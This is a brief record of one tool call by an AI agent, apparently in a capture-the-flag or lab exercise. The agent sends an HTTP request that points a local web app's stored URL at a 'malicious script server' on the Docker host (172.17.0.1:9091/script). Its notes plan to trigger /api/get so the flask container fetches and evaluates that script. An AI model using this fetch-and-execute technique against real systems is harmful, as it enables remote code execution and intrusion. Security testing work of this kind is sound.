# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 设置存储 url 指向宿主机恶意 script 服务器","directly_call_identifier":"set_url_to_host_payload_server","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"url=http://172.17.0.1:9091/script","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32871/api/set"},"next_movements":[{"content":"已将存储 url 指向宿主机 172.17.0.1:9091/script，触发 /api/get 并检查服务器日志是否有 flask 容器侧拉取","id":"verify_script_eval_chain","op":"doing"}]}
```

